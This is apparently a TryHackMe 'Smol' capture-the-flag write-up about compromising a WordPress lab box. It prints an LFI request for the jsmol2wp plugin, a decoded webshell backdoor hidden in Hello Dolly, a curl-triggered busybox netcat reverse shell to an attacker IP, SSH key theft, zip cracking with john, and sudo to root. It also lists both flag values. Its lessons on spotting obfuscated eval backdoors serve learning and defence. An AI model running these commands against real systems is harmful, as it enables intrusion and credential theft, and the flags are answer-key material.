---
tags:
  - CTF
  - TryHackMe
  - writeup
  - backdoor
  - john
  - lfi
  - linux
  - privesc
  - ssrf
  - supply-chain
  - wordpress
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  user: 45edaec653ff9ee06236b7ce72b86963
  root: bf89ea3ea01992353aef1f576214d4e4
---

# Smol — TryHackMe

## Summary
A WordPress site with two vulnerabilities chained together: a known **SSRF/LFI** in the `jsmol2wp` plugin, and a **backdoored Hello Dolly plugin** with hidden RCE. Multi-user privilege escalation chain involving SSH key theft, hash cracking, and a zip file containing credentials for a user with unrestricted sudo.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `45edaec653ff9ee06236b7ce72b86963` |
| Root flag | `bf89ea3ea01992353aef1f576214d4e4` |

---

## Enumeration
```bash
# /etc/hosts
echo "<IP> www.smol.thm" >> /etc/hosts

nmap -sC -sV www.smol.thm
# 22/tcp SSH, 80/tcp Apache WordPress

wpscan --url http://www.smol.thm --enumerate u,p
# Users: admin, wpuser, think, gege, xavi, diego
# Plugin: jsmol2wp v1.07 — known SSRF/LFI vulnerability
```

---

## Step 1 — LFI via jsmol2wp to Read wp-config.php

The jsmol2wp plugin has a known public PoC that allows reading arbitrary files via a `php://filter` wrapper:

```
http://www.smol.thm/wp-content/plugins/jsmol2wp/php/jsmol.php
  ?isform=true
  &call=getRawDataFromDatabase
  &query=php://filter/resource=../../../../wp-config.php
```

Returns `wp-config.php` in plaintext — contains DB credentials for `wpuser`.

> [!tip] php://filter for LFI Without Execution
> The `php://filter/resource=` wrapper reads PHP files as raw text instead of executing them. Essential for extracting `wp-config.php` credentials through LFI without the server parsing the PHP.

---

## Step 2 — WordPress Login → Private Post → Backdoor Hint

Log in to `/wp-admin` as `wpuser:<password>`.

Navigate to Pages — there is a private post titled "Webmaster Tasks!!" which mentions checking the source code of the Hello Dolly plugin for a backdoor.

---

## Step 3 — Read Hello Dolly Backdoor via LFI

```
http://www.smol.thm/wp-content/plugins/jsmol2wp/php/jsmol.php
  ?isform=true
  &call=getRawDataFromDatabase
  &query=php://filter/resource=../../hello.php
```

> [!warning] Supply Chain Backdoor in Default Plugin
> Hello Dolly ships with every WordPress install and is almost never audited. The `eval(base64_decode(...))` line is the red flag -- any obfuscated eval in a plugin file is suspicious regardless of the plugin's "trusted" status.

The plugin contains a suspicious `eval(base64_decode(...))` line not present in the official Hello Dolly source. Decoding the base64 reveals:

```php
if (isset($_GET["\143\155\x64"])) { system($_GET["\143\x6d\144"]); }
```

The octal/hex encoded parameter decodes to `cmd` — a hidden webshell parameter.

---

## Step 4 — Unauthenticated RCE via Hello Dolly Backdoor

The backdoor executes when the WP admin page loads (hello_dolly hook) or via direct URL:

```bash
# Test RCE
curl "http://www.smol.thm/wp-content/plugins/hello.php?cmd=whoami"
# www-data

# Reverse shell — BusyBox mkfifo
curl "http://www.smol.thm/wp-content/plugins/hello.php?cmd=busybox+nc+<YOUR_IP>+4444+-e+sh"
```

```bash
nc -lvnp 4444
# Shell as www-data

# Stabilise
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## Step 5 — User Hopping to think

```bash
# Enumerate home directories
ls /home/
# think  gege  xavi  diego

# SSH key for think
cat /home/think/.ssh/id_rsa
# Copy to Kali, chmod 600, SSH in

ssh -i think_id_rsa think@www.smol.thm
cat /home/think/user.txt
# 45edaec653ff9ee06236b7ce72b86963
```

---

## Step 6 — Lateral to gege → crack zip → xavi

> [!note] Password-Protected Zips in Home Directories
> Old backups and archives in `/home/*/` are reliable credential sources. Use `zip2john` to extract a crackable hash, then `john` with rockyou. The zip often contains old config files with reused passwords.

```bash
# As think or www-data — find the zip
ls /home/gege/
# wordpress.old.zip

# Exfil to Kali
python3 -m http.server 8080     # on target
wget http://<IP>:8080/wordpress.old.zip  # on Kali

# Crack zip password
zip2john wordpress.old.zip > zip.hash
john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
# Password: <gege's cracked password>

# Extract and read wp-config.php inside
unzip -P <password> wordpress.old.zip
cat wordpress.old/wp-config.php
# DB_USER: xavi, DB_PASSWORD: <xavi's password>

su xavi
```

---

## Step 7 — Escalate to Root

```bash
sudo -l
# (ALL : ALL) ALL

sudo su
cat /root/root.txt
# bf89ea3ea01992353aef1f576214d4e4
```

---

## Attack Chain Summary

```
jsmol2wp LFI → wp-config.php → wpuser WP login
  → Private post hints at Hello Dolly backdoor
  → LFI reads hello.php → base64 obfuscated cmd backdoor
  → Unauthenticated RCE via ?cmd= → www-data shell
  → /home/think/.ssh/id_rsa → SSH as think → user flag
  → /home/gege/wordpress.old.zip → zip2john → crack → xavi creds
  → sudo -l → (ALL:ALL) → sudo su → root flag
```

---

## Key Concepts

**jsmol2wp SSRF/LFI**
The `getRawDataFromDatabase` endpoint in jsmol2wp passes the `query` parameter directly to a file read function with no path sanitization. The `php://filter/resource=` wrapper reads arbitrary files as base64 or raw text. No authentication required.

**Backdoored Hello Dolly plugin**
The standard Hello Dolly plugin (ships default with WordPress) was modified to include an `eval(base64_decode(...))` backdoor. The parameter name is obfuscated using octal (`\143\155`) and hex (`\x64`) escape sequences to avoid naive string searches. This is a supply chain attack pattern — malicious code hidden inside a "trusted" plugin that's too small to audit carefully.

**Base64 + octal/hex obfuscation**
Common PHP backdoor pattern: wrap malicious code in `eval(base64_decode(...))`, then further obfuscate string literals inside using `\NNN` octal or `\xNN` hex escapes. Tools: `echo <b64> | base64 -d` then `python3 -c 'print("\143\155\x64")'` to decode the parameter name.

**zip2john**
John the Ripper can extract a crackable hash from password-protected zip files with `zip2john`. Password-protected archives in home directories are reliable credential sources in CTFs and real assessments.

---

## Tools

| Tool | Purpose |
|---|---|
| `wpscan` | WordPress user and plugin enumeration |
| `curl` | LFI exploitation + RCE trigger |
| `zip2john` + `john` | Crack password-protected zip |
| `python3 -m http.server` | Exfil zip from target |
| `ssh -i` | Authenticate with stolen key |

---

## Lessons Learned

1. **Default WordPress plugins are audit targets.** Hello Dolly ships with every WordPress install and is almost never reviewed. It's an ideal backdoor location — small file, nobody reads it, always present.

2. **Obfuscated PHP eval is a detection bypass, not encryption.** Base64 + octal/hex looks intimidating but decodes trivially. `eval(base64_decode(...))` in any plugin file is an automatic red flag regardless of what's inside it.

3. **Private posts in WP can be read by lower-privilege users.** `wpuser` was an author-level account — not admin — but could still read the private "Webmaster Tasks" post. WP private post visibility is role-dependent and often misconfigured.

4. **Password-protected zips in home directories = credential gold.** The extra step (crack the zip) filters out lazy attackers. Always check `/home/*/` for archives, backups, and old config files.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `wpscan` | WordPress enumeration |
| `john` | Password hash cracking |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Smol | Pwned*
